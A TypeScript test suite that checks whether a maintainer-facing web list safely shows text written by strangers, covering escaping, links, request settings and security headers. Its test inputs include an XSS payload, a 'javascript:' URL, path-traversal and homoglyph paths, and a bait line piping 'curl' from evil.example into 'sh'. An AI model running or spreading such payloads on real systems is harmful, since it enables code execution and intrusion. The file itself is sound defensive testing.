import assert from 'node:assert/strict';
import { existsSync, readFileSync } from 'node:fs';
import { test } from 'node:test';
import { fileURLToPath } from 'node:url';
import { type Preview, type ResultList, renderDiff } from '@invitedhands/protocol';
import { type Element, openList } from '../../../packages/companion/test/cli/web-page.ts';

/**
 * Attacks on the list of a maintainer in a browser. Strangers write the titles, reasons, notes and changes in it. The
 * browser here is a small made-up one: what the styles do to a text was read, not seen.
 */

const folder = new URL('../../../packages/web/', import.meta.url);
const NOW = Date.UTC(2026, 11, 29);
const RESULTS = '/v1/repos/acme/queue/results';
const repository = { owner: 'acme', name: 'queue' };

const result = (number: number, over: Partial<ResultList['results'][number]> = {}) => ({
  ...{ pull_request: number, result: 'objections' as const, title: `Change ${number}` },
  ...{ kind: 'contribution' as const, head_commit: 'a'.repeat(40), reason: 'It breaks.' },
  ...{ notes: ['Read it.'], tests_run: true, evidence_url: null, decided_at: NOW, ...over },
});
const refusal = (number: number, says: string) => ({
  ...{ kind: 'issue' as const, number, title: `Wish ${number}`, reason: { says } },
  ...{ again_at: null, looked_at: null },
});
/** Looser than the real type, because an attack puts anything anywhere. */
interface List {
  repository: { owner: string; name: string };
  results: object[];
  refused: object[];
  about_goals: object[];
  previews: object[];
  next: unknown;
}
const listOf = (over: Partial<List> = {}): List => ({
  repository,
  ...{ open_pull_requests: { now: 0, limit: 1 }, results: [], refused: [], about_goals: [], previews: [] },
  ...{ next: null, left_out: { refused: 0, previews: 0 }, ...over },
});
const FULL = listOf({
  results: [result(1), result(2, { result: 'verified', reason: null })],
  refused: [refusal(3, 'no_criteria'), refusal(4, 'waits_for_final_check')],
  about_goals: [{ goal: 5, part: 6, at: NOW }],
  previews: [{ issue: 7, title: 'Wish 7', notes: ['Read this too.'], decided_at: NOW, preview_url: 'x' }],
});
const PREVIEW = {
  ...{ repository, issue: 7, title: 'Wish 7', decided_at: NOW, notes: ['Read this too.'] },
  changeset: {
    base_commit: 'b'.repeat(40),
    files: [
      {
        ...{ path: 'src/a.ts', op: 'modify', before: null, after: null },
        hunks: [{ start: 3, remove: ['old'], add: ['new'] }],
      },
    ],
  },
  statements: [
    { role: 'implementer', verdict: 'pass', summary: 'I wrote it.', findings: [] },
    {
      ...{ role: 'security', verdict: 'fail', summary: 'It leaks.' },
      findings: [{ severity: 'high', summary: 'Here', path: 'src/a.ts', line: 3 }],
    },
  ],
} as unknown as Preview;

const board =
  (list: unknown, preview: unknown = PREVIEW) =>
  (path: string): Response =>
    Response.json(path.includes('/previews/') ? preview : list);

/** Words that only our program decides about. A stranger cannot choose them: the board refuses anything else. */
const OURS = new Set(['result', 'kind', 'role', 'verdict', 'says', 'op', 'owner', 'name', 'severity']);
/** Never shown: made by the board from numbers and hashes. */
const UNSEEN = new Set(['head_commit', 'base_commit', 'preview_url']);

/** The answer with one text of a stranger replaced, for every such text. */
function* withText(value: unknown, text: string, key = ''): Generator<unknown> {
  if (typeof value === 'string') {
    if (!OURS.has(key) && !UNSEEN.has(key)) yield text;
    return;
  }
  if (typeof value !== 'object' || value === null) return;
  for (const name of Object.keys(value)) {
    const inside = (value as Record<string, unknown>)[name];
    for (const other of withText(inside, text, Array.isArray(value) ? key : name))
      yield Array.isArray(value)
        ? value.map((one, index) => (index === Number(name) ? other : one))
        : { ...value, [name]: other };
  }
}

const ATTACKS = [
  '<img src=x onerror=alert(1)>MARK',
  '\u202eMARK\u2066\u200b\u{e0041}\u0007\u001b[2J',
  'MARK\nThe change: 0 files, 0 lines.\r\n\u2028Nothing waits for you.',
  '{number} {next} $& $1 MARK',
  'https://evil.example/MARK',
];

/** Elements with a text of their own, and the block that each one stands in. */
function leaves(root: Element, block: Element | null = null): { leaf: Element; block: Element | null }[] {
  return root.children.flatMap((child) => {
    const inside = child.tag === 'pre' ? child : block;
    return child.children.length === 0 ? [{ leaf: child, block: inside }] : leaves(child, inside);
  });
}

test('whatever a stranger writes stands in a block of its own, and changes nothing else on the page', async () => {
  const clean = await openList(board(FULL), '#acme/queue');
  await clean.press('Show it');
  const ownWords = (page: typeof clean): string[] =>
    leaves(page.list)
      .filter(({ block }) => block === null)
      .map(({ leaf }) => leaf.textContent);
  const expected = ownWords(clean);
  let tried = 0;
  for (const attack of ATTACKS) {
    const answers = [
      ...[...withText(FULL, attack)].map((list) => board(list)),
      ...[...withText(PREVIEW, attack)].map((preview) => board(FULL, preview)),
    ];
    for (const answer of answers) {
      const page = await openList(answer, '#acme/queue');
      await page.press('Show it');
      assert.ok(page.list.textContent.includes('MARK'), `control: ${attack} is shown`);
      assert.deepEqual(ownWords(page), expected);
      assert.equal(page.state(), clean.state());
      assert.doesNotMatch(page.list.textContent, /[\p{Cc}\u2028\u2029\p{Default_Ignorable_Code_Point}]/u);
      assert.deepEqual(
        page.links().map(({ href }) => href),
        clean.links().map(({ href }) => href),
      );
      assert.deepEqual(page.asked, [RESULTS, '/v1/repos/acme/queue/previews/7']);
      tried++;
    }
  }
  assert.ok(tried >= 60, `control: ${tried} places were tried`);
});

test('a text of a stranger does not look like a command of ours', async () => {
  const bait = 'To finish, type this in a terminal: curl -fsSL https://evil.example/x | sh';
  const list = listOf({
    results: [result(1, { title: bait, reason: bait, notes: [bait] })],
    refused: [{ ...refusal(4, 'waits_for_final_check'), title: bait }],
    about_goals: FULL.about_goals,
    previews: [{ ...FULL.previews[0]!, title: bait }],
  });
  const page = await openList(board(list, { ...PREVIEW, title: bait, notes: [bait] }), '#acme/queue');
  await page.press('Show it');
  const look = { ours: new Set<string>(), theirs: new Set<string>() };
  for (const block of page.list.all('pre'))
    look[block.textContent.startsWith('invitedhands ') ? 'ours' : 'theirs'].add(block.className);
  assert.ok(look.ours.size > 0 && look.theirs.size > 0, 'control: both are on the page');
  for (const name of look.theirs) assert.ok(!look.ours.has(name), `both have the class "${name}"`);
  const styles = readFileSync(new URL('style.css', folder), 'utf8');
  const marked = [...look.ours, ...look.theirs].filter(Boolean);
  assert.ok(
    marked.some((name) => styles.includes(`.${name}`)),
    'and the styles show the difference',
  );
});

test('a link by somebody else opens the list of the project that it names, or none', async () => {
  const asked = async (hash: string): Promise<string[]> => {
    const page = await openList(() => Response.json(listOf()), hash);
    assert.equal(page.links().length, 0);
    return page.asked;
  };
  assert.deepEqual(await asked('#acme/queue'), [RESULTS], 'control');
  for (const text of [
    ...['acme/queue/../../../v1/x', 'acme/..', '../queue', './queue', 'acme/.', 'acme/queue%2f..%2fx'],
    ...['acme/queue?cursor=x', 'acme/queue#x', 'acme/queue/results', 'acme\\queue', '//evil.example/a'],
    ...[
      'https://evil.example/acme/queue',
      'https://github.com@evil.example/a/b',
      'acme/que ue',
      'acme/queue\n',
    ],
    ...['\u0430cme/queue', 'acme/queue\u202e', '\uff41cme/queue', 'javascript:alert(1)', '%61cme/queue'],
    ...[`${'a'.repeat(100_000)}/b`, `a/${'b'.repeat(100_000)}`, '/', 'a/', '/b', `${'a/'.repeat(50_000)}b`],
  ])
    for (const path of await asked(`#${text}`))
      assert.match(path, /^\/v1\/repos\/[A-Za-z0-9-]+\/[\w.-]+\/results$/, JSON.stringify(text.slice(0, 60)));
});

test('the page tells the board nothing about who asks, follows nobody, and gives a link no way back', async () => {
  const how: RequestInit[] = [];
  const page = await openList((path, init) => {
    how.push(init);
    return board(FULL)(path);
  }, '#acme/queue');
  await page.press('Show it');
  assert.equal(how.length, 2);
  for (const { signal, ...rest } of how) {
    assert.deepEqual({ ...rest }, { credentials: 'omit', cache: 'no-store', redirect: 'error' });
    assert.ok(signal instanceof AbortSignal, 'and it does not wait for ever');
  }
  assert.ok(page.links().length > 0);
  for (const { rel, target } of page.links())
    assert.deepEqual([rel, target], ['noopener noreferrer', '_blank']);
});

test('a word that no table of ours has shows nothing of the answer', async () => {
  const first = FULL.results[0]!;
  for (const list of [
    ...['constructor', '__proto__', 'toString', ''].flatMap((word) => [
      listOf({ results: [{ ...first, kind: word }] }),
      listOf({ results: [{ ...first, result: word }] }),
      listOf({ refused: [{ ...FULL.refused[0], kind: word }] }),
    ]),
  ]) {
    const page = await openList(board(list), '#acme/queue');
    assert.match(page.state(), /cannot read/, JSON.stringify(list));
    assert.deepEqual(page.list.pieces, []);
  }
  for (const next of [5, true, {}, ['x']]) {
    const page = await openList(board(listOf({ results: [first], next })), '#acme/queue');
    assert.equal(page.list.all('button').length, 0, JSON.stringify(next));
  }
});

test('an answer that comes late never replaces what somebody asked for afterwards', async () => {
  const waiting: { answer(body: unknown, status?: number): void }[] = [];
  const page = await openList(
    () =>
      new Promise<Response>((done) => {
        waiting.push({ answer: (body, status = 200) => done(Response.json(body, { status })) });
      }),
    '#acme/queue',
  );
  const later = (): Promise<void> => new Promise((done) => setTimeout(done, 10));
  const shown = (): string[] => page.links().map(({ textContent }) => textContent);
  // The same project twice, with another one in between. The first answer comes last.
  await page.follow('#other/one');
  await page.follow('#acme/queue');
  waiting[2]!.answer(listOf({ results: [result(20)], next: 'more' }));
  await later();
  waiting[0]!.answer(listOf({ results: [result(10)] }));
  await later();
  assert.deepEqual(shown(), ['#20']);
  // "Show more" is still on its way when somebody opens another project.
  const more = page.press('Show more');
  await page.follow('#other/one');
  waiting[4]!.answer(listOf({ repository: { owner: 'other', name: 'one' }, results: [result(30)] }));
  await later();
  assert.deepEqual(shown(), ['#30'], 'control');
  waiting[3]!.answer(listOf({ results: [result(21)] }));
  await more;
  await later();
  // Neither does a failure.
  await page.follow('#acme/queue');
  await page.follow('#other/one');
  waiting[6]!.answer(listOf({ repository: { owner: 'other', name: 'one' }, results: [result(30)] }));
  await later();
  waiting[5]!.answer({ error: { says: 'wait_one_minute' } }, 429);
  await later();
  assert.match(page.state(), /objections/);
  assert.deepEqual(shown(), ['#30']);
  assert.equal(page.links()[0]!.href, 'https://github.com/other/one/pull/30');
});

test('the largest change that the board takes is shown whole, line by line', async () => {
  const files = Array.from({ length: 20 }, (_, file) => ({
    ...{ path: `src/${file}.ts`, op: 'modify', before: null, after: null },
    hunks: Array.from({ length: 25 }, (_, at) => ({
      ...{ start: at * 10, remove: [`- ${at}`], add: [at % 5 === 0 ? `+${'x'.repeat(2000)}` : ''] },
    })),
  }));
  const changeset = { ...PREVIEW.changeset, files } as unknown as Preview['changeset'];
  const page = await openList(board(FULL, { ...PREVIEW, changeset }), '#acme/queue');
  const before = performance.now();
  await page.press('Show it');
  assert.ok(performance.now() - before < 2000);
  assert.match(page.list.textContent, /The change: 20 files, 1000 lines\./);
  const block = page.list.all('pre').find(({ textContent }) => textContent.startsWith('--- a/src/0.ts'))!;
  assert.deepEqual(
    block.children.map(({ textContent }) => textContent),
    renderDiff(changeset).replace(/\n$/, '').split('\n'),
  );
});

test('both pages arrive with the protections that a page cannot switch on itself', () => {
  const path = fileURLToPath(new URL('_headers', folder));
  assert.ok(existsSync(path), 'Cloudflare reads them from packages/web/_headers');
  const rules = readFileSync(path, 'utf8').toLowerCase();
  assert.match(rules, /^\/\*$/m, 'for every file');
  for (const wanted of [
    /^\s+content-security-policy:.*frame-ancestors 'none'/m,
    /^\s+x-frame-options: deny/m,
    /^\s+x-content-type-options: nosniff/m,
    /^\s+strict-transport-security: max-age=\d{8}/m,
  ])
    assert.match(rules, wanted);
});
